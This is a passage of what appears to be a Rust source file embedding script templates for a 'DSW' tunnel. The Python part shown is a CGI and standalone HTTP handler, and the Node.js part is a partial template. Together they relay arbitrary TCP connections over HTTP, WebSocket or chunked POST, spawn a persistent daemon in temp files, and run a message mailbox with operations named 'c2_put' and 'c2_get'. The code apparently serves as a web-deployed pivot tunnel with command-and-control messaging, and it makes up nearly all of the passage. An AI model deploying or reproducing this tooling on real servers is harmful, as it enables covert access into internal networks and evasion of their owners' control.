                pass
        for st in streams.values():
            close_stream_entry(st)
        if server is not None:
            try:
                server.close()
            except OSError:
                pass
        for path in (DAEMON, DAEMON_STOP):
            try:
                os.unlink(path)
            except OSError:
                pass

def do_pull_stateless(params):
    try:
        os.unlink(STOP)
    except OSError:
        pass
    try:
        max_ms = int(params.get("max_ms", ["15000"])[0])
    except ValueError:
        max_ms = 15000
    max_ms = max(200, min(30000, max_ms))
    headers("application/octet-stream")
    out = sys.stdout.buffer
    deadline = time.monotonic() + max_ms / 1000.0
    streams = {}
    inbuf = b""
    saw_open = False
    while time.monotonic() < deadline:
        if os.path.exists(STOP):
            break
        data = q_take()
        if inbuf:
            data = inbuf + data
            inbuf = b""
        off = 0
        total = len(data)
        pending = []
        while total - off >= 24:
            if data[off] != 1:
                off = total
                break
            typ = data[off + 1]
            tid = data[off + 4:off + 12]
            sid, seq, plen = struct.unpack(">III", data[off + 12:off + 24])
            if plen > 65536 or off + 24 + plen > total:
                break
            payload = data[off + 24:off + 24 + plen]
            off += 24 + plen
            if typ == 7:
                pending.append(enc(tid, 7, 0, 0))
                continue
            if typ == 1:
                saw_open = True
                if sid in streams or plen < 4:
                    pending.append(enc(tid, 6, sid, 0))
                    continue
                pw = struct.unpack(">I", payload[:4])[0]
                target = payload[4:].decode("utf-8", "replace").strip()
                if not target or any(c.isspace() or ord(c) < 32 for c in target):
                    pending.append(enc(tid, 6, sid, 0))
                    continue
                try:
                    if target.startswith("["):
                        end = target.index("]")
                        host = target[1:end]
                        port = int(target[end + 2:])
                    else:
                        host, port_text = target.rsplit(":", 1)
                        port = int(port_text)
                    if not host or port <= 0 or port > 65535:
                        raise ValueError()
                    sock = socket.create_connection((host, port), timeout=5.0)
                    sock.setblocking(False)
                except (OSError, ValueError):
                    pending.append(enc(tid, 6, sid, 0))
                    continue
                streams[sid] = {
                    "sock": sock, "tid": tid, "seq": 0, "send_window": pw,
                    "recv_window": INIT_WIN, "acked": 0, "out": bytearray(),
                    "client_fin": False, "target_fin": False, "shut": False,
                }
                pending.append(enc(tid, 2, sid, 0, struct.pack(">I", INIT_WIN)))
                continue
            st = streams.get(sid)
            if st is None:
                continue
            if typ == 3:
                st["recv_window"] -= plen
                st["out"].extend(payload)
            elif typ == 4 and plen == 4:
                st["send_window"] += struct.unpack(">I", payload)[0]
            elif typ == 5:
                st["client_fin"] = True
            elif typ == 6:
                try:
                    st["sock"].close()
                except OSError:
                    pass
                del streams[sid]
        if off < total:
            inbuf = data[off:]
        read_list = []
        for sid in list(streams.keys()):
            st = streams[sid]
            if st["out"]:
                try:
                    sent = st["sock"].send(st["out"])
                    if sent > 0:
                        del st["out"][:sent]
                        st["acked"] += sent
                        if st["acked"] >= INIT_WIN // 2:
                            delta = st["acked"]
                            st["acked"] = 0
                            st["recv_window"] += delta
                            pending.append(enc(st["tid"], 4, sid, 0, struct.pack(">I", delta)))
                except (BlockingIOError, InterruptedError):
                    pass
                except OSError:
                    pending.append(enc(st["tid"], 6, sid, 0))
                    try:
                        st["sock"].close()
                    except OSError:
                        pass
                    del streams[sid]
                    continue
            if st["client_fin"] and not st["out"] and not st["shut"]:
                try:
                    st["sock"].shutdown(socket.SHUT_WR)
                except OSError:
                    pass
                st["shut"] = True
            if not st["target_fin"] and st["send_window"] > 0:
                read_list.append(sid)
        if read_list:
            socks = [streams[sid]["sock"] for sid in read_list]
            try:
                readable, _, _ = select.select(socks, [], [], 0.01)
            except (OSError, ValueError):
                readable = []
            for sid in read_list:
                if sid not in streams:
                    continue
                st = streams[sid]
                if st["sock"] not in readable:
                    continue
                try:
                    want = int(min(MAX_FRAME, st["send_window"]))
                    chunk = st["sock"].recv(want)
                except (BlockingIOError, InterruptedError):
                    continue
                except OSError:
                    pending.append(enc(st["tid"], 6, sid, 0))
                    try:
                        st["sock"].close()
                    except OSError:
                        pass
                    del streams[sid]
                    continue
                if chunk == b"":
                    pending.append(enc(st["tid"], 5, sid, st["seq"]))
                    st["seq"] += 1
                    st["target_fin"] = True
                elif chunk:
                    st["send_window"] -= len(chunk)
                    pending.append(enc(st["tid"], 3, sid, st["seq"], chunk))
                    st["seq"] += 1
        else:
            time.sleep(0.015)
        for sid in [k for k, v in streams.items() if v["target_fin"] and v["client_fin"] and not v["out"]]:
            try:
                streams[sid]["sock"].close()
            except OSError:
                pass
            del streams[sid]
        if pending:
            out.write(b"".join(pending))
            out.flush()
        if saw_open and not streams:
            break
    for st in streams.values():
        try:
            st["sock"].close()
        except OSError:
            pass

WS_LOCK = threading.Lock()
WS_SEND_LOCK = threading.Lock()
WS_STATE = {
    "active": None,
    "generation": 0,
    "pending": [],
    "cursor": 0,
    "leftover": b"",
    "pid": None,
    "puller": None,
    "stop": None,
}

def ws_send_raw(conn, opcode, payload=b""):
    if isinstance(payload, str):
        payload = payload.encode("utf-8")
    header = bytearray()
    header.append(0x80 | opcode)
    n = len(payload)
    if n < 126:
        header.append(n)
    elif n <= 65535:
        header.append(126)
        header.extend(struct.pack(">H", n))
    else:
        header.append(127)
        header.extend(struct.pack(">Q", n))
    conn.sendall(bytes(header) + payload)

def ws_send_frame(conn, opcode, payload=b""):
    with WS_SEND_LOCK:
        ws_send_raw(conn, opcode, payload)

def ws_read_frame(rfile):
    header = rfile.read(2)
    if header is None or len(header) < 2:
        return None
    b0, b1 = header[0], header[1]
    fin = (b0 & 0x80) != 0
    opcode = b0 & 0x0F
    masked = (b1 & 0x80) != 0
    length = b1 & 0x7F
    if length == 126:
        ext = rfile.read(2)
        if len(ext) < 2:
            return None
        length = struct.unpack(">H", ext)[0]
    elif length == 127:
        ext = rfile.read(8)
        if len(ext) < 8:
            return None
        length = struct.unpack(">Q", ext)[0]
    if length > 8 * 1024 * 1024:
        raise ValueError("ws frame too large")
    mask = rfile.read(4) if masked else b"\x00\x00\x00\x00"
    if len(mask) < 4:
        return None
    payload = rfile.read(length) if length > 0 else b""
    if len(payload) < length:
        return None
    if masked:
        payload = bytes(payload[i] ^ mask[i & 3] for i in range(length))
    return (fin, opcode, payload)

def transport_send_frame(active, frame):
    if hasattr(active, "send_frame"):
        active.send_frame(frame)
    else:
        ws_send_raw(active, 0x2, frame)

def ws_puller_loop(dinfo, stop_evt):
    dsock = None
    try:
        with WS_LOCK:
            cursor = WS_STATE["cursor"]
        dsock = socket.create_connection(("127.0.0.1", int(dinfo["port"])), timeout=2.0)
        dsock.settimeout(2.0)
        dsock.sendall(("PULL " + str(dinfo["token"]) + " " + str(cursor) + "\n").encode("utf-8"))
        ok_line = b""
        while len(ok_line) < 128 and not ok_line.endswith(b"\n"):
            chunk = dsock.recv(1)
            if not chunk:
                return
            ok_line += chunk
        if ok_line.strip() != b"OK":
            return
        dsock.settimeout(0.2)
        idle_since = None
        while not stop_evt.is_set():
            try:
                data = dsock.recv(65536)
            except socket.timeout:
                with WS_LOCK:
                    active = WS_STATE["active"]
                if active is None:
                    if idle_since is None:
                        idle_since = time.monotonic()
                    elif time.monotonic() - idle_since >= 1.5:
                        return
                else:
                    idle_since = None
                continue
            except OSError:
                return
            if not data:
                return
            idle_since = None
            with WS_LOCK:
                WS_STATE["cursor"] += len(data)
                WS_STATE["leftover"] += data
                buf = WS_STATE["leftover"]
                off = 0
                frames = []
                while len(buf) - off >= 24:
                    if buf[off] != 1:
                        off = len(buf)
                        break
                    plen = struct.unpack(">I", buf[off + 20:off + 24])[0]
                    if plen > 65536:
                        off = len(buf)
                        break
                    total = 24 + plen
                    if len(buf) - off < total:
                        break
                    frames.append(buf[off:off + total])
                    off += total
                WS_STATE["leftover"] = buf[off:]
                if not frames:
                    continue
                active = WS_STATE["active"]
                if active is None:
                    WS_STATE["pending"].extend(frames)
                    continue
                for frame in frames:
                    try:
                        with WS_SEND_LOCK:
                            transport_send_frame(active, frame)
                    except Exception:
                        WS_STATE["pending"].append(frame)
                        WS_STATE["active"] = None
                        break
    except Exception:
        pass
    finally:
        try:
            if dsock is not None:
                dsock.close()
        except OSError:
            pass
        with WS_LOCK:
            if WS_STATE.get("puller") is threading.current_thread():
                WS_STATE["puller"] = None

def ws_attach(conn, dinfo):
    old = None
    start_puller = False
    pending = []
    with WS_LOCK:
        if WS_STATE["pid"] != dinfo.get("pid"):
            WS_STATE["pid"] = dinfo.get("pid")
            WS_STATE["cursor"] = 0
            WS_STATE["leftover"] = b""
            WS_STATE["pending"] = []
        old = WS_STATE["active"]
        WS_STATE["active"] = conn
        WS_STATE["generation"] += 1
        puller = WS_STATE.get("puller")
        if puller is None or not puller.is_alive():
            stop_evt = threading.Event()
            WS_STATE["stop"] = stop_evt
            thread = threading.Thread(target=ws_puller_loop, args=(dinfo, stop_evt), daemon=True)
            WS_STATE["puller"] = thread
            start_puller = True
        pending = list(WS_STATE["pending"])
        WS_STATE["pending"] = []
        for frame in pending:
            try:
                with WS_SEND_LOCK:
                    transport_send_frame(conn, frame)
            except Exception:
                WS_STATE["pending"].append(frame)
                break
    if old is not None and old is not conn:
        def close_old():
            time.sleep(1.5)
            try:
                old.close()
            except Exception:
                pass
        threading.Thread(target=close_old, daemon=True).start()
    if start_puller:
        WS_STATE["puller"].start()

def ws_detach(conn):
    with WS_LOCK:
        if WS_STATE["active"] is conn:
            WS_STATE["active"] = None

def ws_client_loop(rfile, conn):
    frag = b""
    while True:
        try:
            frame = ws_read_frame(rfile)
        except Exception:
            break
        if frame is None:
            break
        fin, opcode, payload = frame
        if opcode == 0x8:
            try:
                ws_send_frame(conn, 0x8, b"")
            except OSError:
                pass
            break
        if opcode == 0x9:
            try:
                ws_send_frame(conn, 0xA, payload)
            except OSError:
                break
            continue
        if opcode == 0xA:
            continue
        if opcode == 0x2:
            if fin:
                q_write(payload)
            else:
                frag = payload
        elif opcode == 0x0:
            frag += payload
            if fin:
                q_write(frag)
                frag = b""
        else:
            break

class HttpChunkTransport:
    def __init__(self, wfile, conn):
        self.wfile = wfile
        self.conn = conn
        self.closed = False
        self.lock = threading.Lock()

    def send_frame(self, payload):
        if self.closed:
            raise OSError("transport closed")
        data = ("%x\r\n" % len(payload)).encode("ascii") + payload + b"\r\n"
        with self.lock:
            self.wfile.write(data)
            self.wfile.flush()

    def finish(self):
        if self.closed:
            return
        self.closed = True
        try:
            with self.lock:
                self.wfile.write(b"0\r\n\r\n")
                self.wfile.flush()
        except Exception:
            pass

    def close(self):
        if self.closed:
            return
        self.finish()
        try:
            self.conn.close()
        except Exception:
            pass

def read_chunked_frames(rfile):
    while True:
        line = rfile.readline(256)
        if not line:
            break
        text = line.decode("latin-1").strip()
        if not text:
            continue
        try:
            size = int(text.split(";")[0].strip(), 16)
        except ValueError:
            break
        if size == 0:
            while True:
                trailer = rfile.readline(4096)
                if not trailer or trailer in (b"\r\n", b"\n"):
                    break
            break
        data = rfile.read(size)
        if data is None or len(data) < size:
            break
        crlf = rfile.read(2)
        if crlf is None or len(crlf) < 2:
            break
        if data:
            q_write(data)

class DswStandaloneHandler(http.server.BaseHTTPRequestHandler):
    protocol_version = "HTTP/1.1"
    def log_message(self, *args):
        pass
    def token_ok(self):
        token = self.headers.get("X-DSW-Tunnel-Token", "")
        return bool(token) and hmac.compare_digest(hashlib.sha256(token.encode("utf-8")).hexdigest(), HASH)
    def send_plain(self, status, body, ctype="text/plain"):
        self.send_response(status)
        self.send_header("Content-Type", ctype)
        self.send_header("Content-Length", str(len(body)))
        self.send_header("Connection", "close")
        self.end_headers()
        try:
            self.wfile.write(body)
            self.wfile.flush()
        except OSError:
            pass
        self.close_connection = True
    def ws_disabled(self):
        return os.environ.get("DSW_DISABLE_WS", "").strip() == "1"
    def handle_http_duplex(self):
        if not self.token_ok():
            self.send_plain(403, b"AUTH_FAIL")
            return
        if "chunked" not in (self.headers.get("Transfer-Encoding") or "").lower():
            self.send_plain(400, b"chunked required")
            return
        info = daemon_ensure()
        if not info.get("ok"):
            self.send_plain(503, b"DAEMON_UNAVAILABLE")
            return
        dinfo = daemon_info()
        if dinfo is None:
            self.send_plain(503, b"DAEMON_UNAVAILABLE")
            return
        self.wfile.write(("HTTP/1.1 200 OK\r\nContent-Type: application/octet-stream\r\nCache-Control: no-store\r\nX-Accel-Buffering: no\r\nTransfer-Encoding: chunked\r\nConnection: close\r\n\r\n").encode("latin-1"))
        self.wfile.flush()
        self.close_connection = True
        transport = HttpChunkTransport(self.wfile, self.connection)
        try:
            ws_attach(transport, dinfo)
            read_chunked_frames(self.rfile)
        except Exception:
            pass
        finally:
            ws_detach(transport)
            transport.finish()
    def handle_ws(self):
        if not self.token_ok():
            self.send_plain(403, b"AUTH_FAIL")
            return
        key = self.headers.get("Sec-WebSocket-Key", "")
        if not key:
            self.send_plain(400, b"missing key")
            return
        info = daemon_ensure()
        if not info.get("ok"):
            self.send_plain(503, b"DAEMON_UNAVAILABLE")
            return
        dinfo = daemon_info()
        if dinfo is None:
            self.send_plain(503, b"DAEMON_UNAVAILABLE")
            return
        accept = base64.b64encode(hashlib.sha1((key + "258EAFA5-E914-47DA-95CA-C5AB0DC85B11").encode("utf-8")).digest()).decode("ascii")
        self.wfile.write(("HTTP/1.1 101 Switching Protocols\r\nUpgrade: websocket\r\nConnection: Upgrade\r\nSec-WebSocket-Accept: " + accept + "\r\n\r\n").encode("latin-1"))
        self.wfile.flush()
        self.close_connection = True
        conn = self.connection
        try:
            ws_attach(conn, dinfo)
            ws_client_loop(self.rfile, conn)
        except Exception:
            pass
        finally:
            ws_detach(conn)
    def proxy_cgi(self, parsed):
        length = 0
        try:
            length = int(self.headers.get("Content-Length") or 0)
        except ValueError:
            length = 0
        body = self.rfile.read(length) if length > 0 else b""
        env = dict(os.environ)
        env.update({
            "REQUEST_METHOD": self.command,
            "QUERY_STRING": parsed.query,
            "SCRIPT_NAME": parsed.path,
            "PATH_INFO": parsed.path,
            "SERVER_NAME": self.server.server_address[0],
            "SERVER_PORT": str(self.server.server_address[1]),
            "SERVER_PROTOCOL": self.request_version,
            "REMOTE_ADDR": self.client_address[0],
            "CONTENT_LENGTH": str(len(body)),
            "CONTENT_TYPE": self.headers.get("Content-Type", ""),
        })
        for key, value in self.headers.items():
            name = "HTTP_" + key.upper().replace("-", "_")
            if name not in ("HTTP_CONTENT_LENGTH", "HTTP_CONTENT_TYPE"):
                env[name] = value
        proc = None
        try:
            proc = subprocess.Popen(
                [sys.executable, os.path.abspath(__file__)],
                stdin=subprocess.PIPE, stdout=subprocess.PIPE,
                stderr=subprocess.DEVNULL, env=env,
            )
            if body:
                proc.stdin.write(body)
            proc.stdin.close()
            status = 200
            out_headers = []
            while True:
                line = proc.stdout.readline()
                if not line or line in (b"\r\n", b"\n"):
                    break
                text = line.decode("latin-1").strip("\r\n")
                if ":" not in text:
                    continue
                key, value = text.split(":", 1)
                if key.lower() == "status":
                    try:
                        status = int(value.strip().split()[0])
                    except Exception:
                        pass
                else:
                    out_headers.append((key.strip(), value.strip()))
            self.send_response(status)
            for key, value in out_headers:
                if key.lower() not in ("content-length", "transfer-encoding", "connection"):
                    self.send_header(key, value)
            self.send_header("Connection", "close")
            self.end_headers()
            self.close_connection = True
            while True:
                chunk = proc.stdout.read(8192)
                if not chunk:
                    break
                self.wfile.write(chunk)
                self.wfile.flush()
        except Exception:
            try:
                self.send_plain(502, b"CGI proxy error")
            except Exception:
                pass
        finally:
            if proc is not None:
                try:
                    proc.wait(timeout=25)
                except Exception:
                    try:
                        proc.kill()
                    except Exception:
                        pass
    def do_GET(self):
        parsed = urlparse(self.path)
        params = parse_qs(parsed.query)
        op = params.get("op", [""])[0]
        if op == "ws" and not self.ws_disabled() and self.headers.get("Upgrade", "").lower() == "websocket":
            self.handle_ws()
            return
        if op == "ping":
            if not self.token_ok():
                self.send_plain(403, b"AUTH_FAIL")
                return
            info = {"ok": True, "runtime": "python", "version": sys.version.split()[0], "http_duplex": True}
            if not self.ws_disabled():
                info["websocket"] = True
            body = json.dumps(info).encode("utf-8")
            self.send_plain(200, body, "application/json")
            return
        if op == "probe_stream":
            if not self.token_ok():
                self.send_plain(403, b"AUTH_FAIL")
                return
            self.send_response(200)
            self.send_header("Content-Type", "application/octet-stream")
            self.send_header("Cache-Control", "no-store")
            self.send_header("X-Accel-Buffering", "no")
            self.send_header("Connection", "close")
            self.end_headers()
            try:
                self.wfile.write(b"DSW_PROBE:0\n")
                self.wfile.flush()
                time.sleep(0.15)
                self.wfile.write(b"DSW_PROBE:1\n")
                self.wfile.flush()
            except OSError:
                pass
            self.close_connection = True
            return
        self.proxy_cgi(parsed)
    def do_POST(self):
        parsed = urlparse(self.path)
        params = parse_qs(parsed.query)
        if params.get("op", [""])[0] == "duplex":
            self.handle_http_duplex()
            return
        self.proxy_cgi(parsed)

def serve_main(port):
    class DswServer(http.server.ThreadingHTTPServer):
        daemon_threads = True
        allow_reuse_address = True
    server = DswServer(("0.0.0.0", int(port)), DswStandaloneHandler)
    tls_cert = os.environ.get("DSW_TLS_CERT", "").strip()
    tls_key = os.environ.get("DSW_TLS_KEY", "").strip()
    if tls_cert and tls_key:
        ctx = ssl.SSLContext(ssl.PROTOCOL_TLS_SERVER)
        ctx.load_cert_chain(tls_cert, tls_key)
        server.socket = ctx.wrap_socket(server.socket, server_side=True)
    try:
        server.serve_forever()
    except KeyboardInterrupt:
        pass

def main():
    token = os.environ.get("HTTP_X_DSW_TUNNEL_TOKEN", "")
    if not token or not hmac.compare_digest(hashlib.sha256(token.encode("utf-8")).hexdigest(), HASH):
        headers("text/plain", "403 Forbidden")
        sys.stdout.buffer.write(b"AUTH_FAIL")
        sys.stdout.buffer.flush()
        return
    method = os.environ.get("REQUEST_METHOD", "GET")
    if mesh_dispatch(method):
        return
    params = parse_qs(os.environ.get("QUERY_STRING", ""))
    op = params.get("op", ["ping"])[0]
    if op == "ping":
        send_json({"ok": True, "runtime": "python", "version": sys.version.split()[0]})
    elif op == "start":
        send_json(daemon_ensure())
    elif op == "resolve":
        host = params.get("host", [""])[0].strip()
        if not host or len(host) > 253 or any(c.isspace() or ord(c) < 32 for c in host):
            send_json({"ok": False, "error": "bad host"})
            return
        ips = []
        try:
            ipaddress.ip_address(host)
            ips.append(host)
        except ValueError:
            try:
                for item in socket.getaddrinfo(host, None, type=socket.SOCK_STREAM):
                    ip = item[4][0]
                    if ip not in ips:
                        ips.append(ip)
            except OSError:
                pass
        send_json({"ok": True, "ips": ips})
    elif op == "probe_stream":
        headers("application/octet-stream")
        sys.stdout.buffer.write(b"DSW_PROBE:0\n")
        sys.stdout.buffer.flush()
        time.sleep(0.15)
        sys.stdout.buffer.write(b"DSW_PROBE:1\n")
        sys.stdout.buffer.flush()
    elif op == "push":
        if method != "POST":
            send_json({"ok": False, "error": "POST required"})
            return
        body = read_body()
        if len(body) > 1048576:
            send_json({"ok": False, "error": "too large"})
            return
        ok = q_write(body)
        send_json({"ok": ok, "bytes": len(body)})
    elif op == "stop":
        try:
            with open(STOP, "wb") as f:
                f.write(b"1")
        except OSError:
            pass
        send_json({"ok": True})
    elif op == "destroy":
        try:
            with open(DAEMON_STOP, "wb") as f:
                f.write(b"1")
        except OSError:
            pass
        for _ in range(25):
            if not os.path.exists(DAEMON):
                break
            time.sleep(0.02)
        for path in (DAEMON, DAEMON_TMP, DAEMON_LOCK, DAEMON_STOP, QUEUE, STOP, MBOX, MBOX_TMP, MBOX_LOCK):
            try:
                os.unlink(path)
            except OSError:
                pass
        send_json({"ok": True})
    elif op == "c2_put":
        if method != "POST":
            send_json({"ok": False, "error": "POST required"})
        else:
            do_c2_put()
    elif op == "c2_get":
        do_c2_get(params)
    elif op == "c2_clear":
        do_c2_clear()
    elif op == "pull":
        do_pull(params)
    else:
        headers("text/plain", "400 Bad Request")
        sys.stdout.buffer.write(b"BAD_OP")
        sys.stdout.buffer.flush()

if len(sys.argv) >= 3 and sys.argv[1] == "daemon":
    try:
        daemon_main(sys.argv[2])
    except Exception:
        pass
elif len(sys.argv) >= 2 and sys.argv[1] in ("serve", "server"):
    try:
        serve_main(int(sys.argv[2]) if len(sys.argv) >= 3 else int(os.environ.get("PORT", "8000")))
    except Exception:
        pass
else:
    try:
        main()
    except Exception:
        pass
"###;

const NODE_TUNNEL_TEMPLATE: &str = r###"#!/usr/bin/env node
'use strict';
const http = require('http');
const https = require('https');
const fs = require('fs');
const os = require('os');
const path = require('path');
const net = require('net');
const dns = require('dns');
const crypto = require('crypto');
const cp = require('child_process');
const dgram = require('dgram');
const tls = require('tls');

const HASH = "__TOKEN_HASH__";
const MAX_FRAME = 16384;
const INIT_WIN = 262144;
const MAX_PUSH = 1048576;
const QUEUE = path.join(os.tmpdir(), "dsw_t_" + HASH.slice(0, 24));
const STOP = QUEUE + ".stop";
const LOCK = QUEUE + ".lock";
const MBOX = QUEUE + ".mailbox";
const MBOX_TMP = QUEUE + ".mailbox.tmp";
const DAEMON = QUEUE + ".daemon";
const DAEMON_TMP = QUEUE + ".daemon.tmp";
const DAEMON_LOCK = QUEUE + ".daemon.lock";
const DAEMON_STOP = QUEUE + ".daemon.stop";
const MBOX_MAX_MESSAGES = 64;
const MBOX_MAX_BYTES = 1048576;
const MBOX_MAX_MESSAGE = 262144;
const MBOX_TTL_SECS = 300;

function sleep(ms) { return new Promise((resolve) => setTimeout(resolve, ms)); }
function syncSleep(ms) {
  try { Atomics.wait(new Int32Array(new SharedArrayBuffer(4)), 0, 0, ms); } catch (e) {}
}
function withLock(fn) {
  const deadline = Date.now() + 2000;
  for (;;) {
    try { fs.mkdirSync(LOCK); break; }
    catch (e) {
      if (e.code !== "EEXIST") break;
      if (Date.now() > deadline) { try { fs.rmdirSync(LOCK); } catch (_) {} }
      syncSleep(2);
    }
  }
  try { return fn(); } finally { try { fs.rmdirSync(LOCK); } catch (e) {} }
}
function qWrite(data) { withLock(() => fs.appendFileSync(QUEUE, data)); }
function qTake() {
  return withLock(() => {
    let data = Buffer.alloc(0);
    try { data = fs.readFileSync(QUEUE); } catch (e) {}
    try { fs.truncateSync(QUEUE, 0); } catch (e) {}
    return data;
  });
}
function c2Load() {
  let raw = "";
  try { raw = fs.readFileSync(MBOX, "utf8"); } catch (e) {}
  let next = 1;
  let msgs = [];
  if (raw) {
    try {
      const state = JSON.parse(raw);
      if (state && typeof state === "object") {
        if (typeof state.next === "number" && Number.isFinite(state.next) && state.next >= 1) {
          next = Math.floor(state.next);
        }
        if (Array.isArray(state.messages)) {
          for (const item of state.messages) {
            if (!item || typeof item !== "object") continue;
            if (!Number.isFinite(item.id) || !Number.isFinite(item.ts) || typeof item.data !== "string") continue;
            msgs.push({ id: Math.floor(item.id), ts: Math.floor(item.ts), data: item.data });
          }
        }
      }
    } catch (e) {}
  }
  const now = Math.floor(Date.now() / 1000);
  const kept = [];
  let total = 0;
  for (const item of msgs) {
    if (now - item.ts > MBOX_TTL_SECS) continue;
    kept.push(item);
    total += Math.floor((item.data.length * 3) / 4);
  }
  while (kept.length > MBOX_MAX_MESSAGES || total > MBOX_MAX_BYTES) {
    const old = kept.shift();
    total -= Math.floor((old.data.length * 3) / 4);
  }
  return { next, msgs: kept };
}
function c2Save(state) {
  try {
    const payload = JSON.stringify({ next: state.next, messages: state.msgs });
    fs.writeFileSync(MBOX_TMP, payload, "utf8");
    try { fs.renameSync(MBOX_TMP, MBOX); }
    catch (e) {
      try { fs.unlinkSync(MBOX); } catch (_) {}
      fs.renameSync(MBOX_TMP, MBOX);
    }
    return true;
  } catch (e) { return false; }
}
function c2Put(body) {
  return withLock(() => {
    const state = c2Load();
    const id = state.next;
    state.msgs.push({
      id,
      ts: Math.floor(Date.now() / 1000),
      data: body.toString("base64"),
    });
    let total = 0;
    for (const item of state.msgs) total += Math.floor((item.data.length * 3) / 4);
    while (state.msgs.length > MBOX_MAX_MESSAGES || total > MBOX_MAX_BYTES) {
      const old = state.msgs.shift();
      total -= Math.floor((old.data.length * 3) / 4);
    }
    const ok = c2Save({ next: id + 1, msgs: state.msgs });
    return { ok, id, count: state.msgs.length };
  });
}
function c2Get(after, limit) {
  return withLock(() => {
    const state = c2Load();
    c2Save(state);
    const messages = [];
    for (const item of state.msgs) {
      if (item.id > after) {
        messages.push({ id: item.id, data: item.data });
        if (messages.length >= limit) break;
      }
    }
    return { ok: true, messages, next: state.next };
  });
}
function c2Clear() {
  return withLock(() => {
    const state = c2Load();
    return { ok: c2Save({ next: state.next, msgs: [] }) };
  });
}
function enc(tid, typ, sid, seq, payload) {
  const p = payload || Buffer.alloc(0);
  const b = Buffer.alloc(24 + p.length);
  b[0] = 1; b[1] = typ; b[2] = 0; b[3] = 0;
  tid.copy(b, 4);
  b.writeUInt32BE(sid >>> 0, 12);
  b.writeUInt32BE(seq >>> 0, 16);
  b.writeUInt32BE(p.length, 20);
  p.copy(b, 24);
  return b;
}
function u32(value) {
  const b = Buffer.alloc(4);
  b.writeUInt32BE(value >>> 0, 0);
  return b;
}
function parseFrames(buf) {
  const frames = [];
  let off = 0;
  while (buf.length - off >= 24) {
    if (buf[off] !== 1) { off = buf.length; break; }
    const typ = buf[off + 1];
    const tid = Buffer.from(buf.subarray(off + 4, off + 12));
    const sid = buf.readUInt32BE(off + 12);
    const seq = buf.readUInt32BE(off + 16);
    const plen = buf.readUInt32BE(off + 20);
    if (plen > 65536 || off + 24 + plen > buf.length) break;
    const payload = Buffer.from(buf.subarray(off + 24, off + 24 + plen));
    off += 24 + plen;
    frames.push({ typ, tid, sid, seq, payload });
  }
  return { frames, rest: buf.subarray(off) };
}
function authOk(token) {
  if (!token) return false;
  const got = Buffer.from(crypto.createHash("sha256").update(String(token), "utf8").digest("hex"));
  const exp = Buffer.from(HASH);
  return got.length === exp.length && crypto.timingSafeEqual(got, exp);
}
function cgiOut() {
  let started = false;
  return {
    meshNode: "",
    start(type, status) {
      if (started) return;
      started = true;
      let h = "";
      if (status) h += "Status: " + status + "\r\n";
      h += "Content-Type: " + type + "\r\nCache-Control: no-store\r\nX-Accel-Buffering: no\r\n";
      if (this.meshNode) h += "X-DSW-Mesh-Node: " + this.meshNode + "\r\n";
      h += "\r\n";
      fs.writeSync(1, h);
    },
    rawStart(status, headers) {
      if (started) return;
      started = true;
      let h = "";
      const code = status ? parseInt(String(status), 10) || 200 : 200;
      if (code !== 200) h += "Status: " + code + "\r\n";
      for (const [name, value] of headers) {
        if (!name || /[\r\n]/.test(name) || /[\r\n]/.test(String(value))) continue;
        h += name + ": " + value + "\r\n";
      }
      h += "Cache-Control: no-store\r\nX-Accel-Buffering: no\r\n\r\n";
      fs.writeSync(1, h);
    },
    write(buf) {
      if (!started) this.start("application/octet-stream");
      const b = Buffer.isBuffer(buf) ? buf : Buffer.from(String(buf));
      if (b.length) fs.writeSync(1, b);
    },
    end() {},
  };
}
function httpOut(res) {
  let started = false;
  return {
    meshNode: "",
    start(type, status) {
      if (started) return;
      started = true;
      const code = status ? parseInt(String(status), 10) || 200 : 200;
      const headers = {
        "Content-Type": type,
        "Cache-Control": "no-store",
        "X-Accel-Buffering": "no",
      };
      if (this.meshNode) headers["X-DSW-Mesh-Node"] = this.meshNode;
      res.writeHead(code, headers);
      res.flushHeaders();
    },
    rawStart(status, headers) {
      if (started) return;
      started = true;
      const code = status ? parseInt(String(status), 10) || 200 : 200;
      const obj = {
        "Cache-Control": "no-store",
        "X-Accel-Buffering": "no",
      };
      let hasType = false;
      for (const [name, value] of headers) {
        if (!name || /[\r\n]/.test(name) || /[\r\n]/.test(String(value))) continue;
        if (name.toLowerCase() === "content-type") hasType = true;
        obj[name] = value;
      }
      if (!hasType) obj["Content-Type"] = "application/octet-stream";
      res.writeHead(code, obj);
      res.flushHeaders();
    },
    write(buf) {
      if (!started) this.start("application/octet-stream");
      res.write(buf);
    },
    end() { res.end(); },
  };
}
function sendJson(out, obj, status) {
  out.start("application/json", status || null);
  out.write(Buffer.from(JSON.stringify(obj)));
  out.end();
}

function tokenEquals(a, b) {
  const ba = Buffer.from(String(a), "utf8");
  const bb = Buffer.from(String(b), "utf8");
  return ba.length === bb.length && crypto.timingSafeEqual(ba, bb);
}
function daemonInfo() {
  let raw = "";
  try { raw = fs.readFileSync(DAEMON, "utf8"); } catch (e) { return null; }
  try {
    const info = JSON.parse(raw);
    if (!info || typeof info !== "object") return null;
    const port = parseInt(info.port, 10);
    const token = typeof info.token === "string" ? info.token : "";
    if (!Number.isInteger(port) || port <= 0 || port > 65535 || !token) return null;
    return { port, token, pid: info.pid };
  } catch (e) { return null; }
}
function daemonProbe(info) {
  return new Promise((resolve) => {
    let done = false;
    const sock = net.createConnection({ host: "127.0.0.1", port: info.port });
    const finish = (value) => {
      if (done) return;
      done = true;
      clearTimeout(timer);
      try { sock.destroy(); } catch (e) {}
      resolve(value);
    };
    const timer = setTimeout(() => finish(false), 800);
    sock.setNoDelay(true);
    sock.on("connect", () => {
      try { sock.write("PING " + info.token + "\n"); } catch (e) { finish(false); }
    });
    sock.on("data", (chunk) => {
      if (String(chunk).indexOf("PONG") >= 0) finish(true);
    });
    sock.on("error", () => finish(false));
    sock.on("timeout", () => finish(false));
    sock.on("close", () => finish(false));
  });
}
async function withDaemonLock(fn) {
  const deadline = Date.now() + 2500;
  for (;;) {
    try { fs.mkdirSync(DAEMON_LOCK); break; }
    catch (e) {
      if (e.code !== "EEXIST") return { ok: false, error: "lock failed" };
      if (Date.now() > deadline) { try { fs.rmdirSync(DAEMON_LOCK); } catch (_) {} }
      await sleep(5);
    }
  }
  try { return await fn(); }
  finally { try { fs.rmdirSync(DAEMON_LOCK); } catch (e) {} }
}
async function daemonEnsure() {
  try {
    return await withDaemonLock(async () => {
      let info = daemonInfo();
      if (info && await daemonProbe(info)) {
        return { ok: true, persistent: true, fresh: false };
      }
      try { fs.unlinkSync(DAEMON); } catch (e) {}
      try { fs.unlinkSync(DAEMON_STOP); } catch (e) {}
      try {
